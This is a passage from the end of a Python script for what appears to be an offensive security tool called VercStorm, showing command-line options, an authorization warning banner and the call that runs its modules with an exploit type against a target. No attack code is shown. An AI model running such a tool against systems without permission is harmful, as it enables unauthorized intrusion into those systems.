                        help="Concurrent threads (default: 50)")
    parser.add_argument("--delay", "-d", type=float, default=0,
                        help="Delay between requests in seconds (default: 0)")
    parser.add_argument("--proxy", help="HTTP proxy (e.g., http://127.0.0.1:8080)")
    parser.add_argument("--output", "-o", default="vercstorm_report",
                        help="Output file base name (default: vercstorm_report)")
    parser.add_argument("--verbose", "-v", action="store_true",
                        help="Verbose output")
    
    args = parser.parse_args()
    
    modules = [m.strip() for m in args.modules.split(",")]
    
    print(f"{Fore.YELLOW}{'!'*60}{Style.RESET_ALL}")
    print(f"{Fore.YELLOW}!  AUTHORIZATION REQUIRED: This tool is for authorized testing only !{Style.RESET_ALL}")
    print(f"{Fore.YELLOW}{'!'*60}{Style.RESET_ALL}")
    print()
    
    engine = VercStorm(
        target=args.target,
        verbose=args.verbose,
        threads=args.threads,
        proxy=args.proxy,
        delay=args.delay,
        output=args.output,
    )
    
    asyncio.run(engine.run(
        modules=modules,
        exploit_type=args.exploit_type,
        target_path=args.target_path,
    ))


if __name__ == "__main__":
    main()
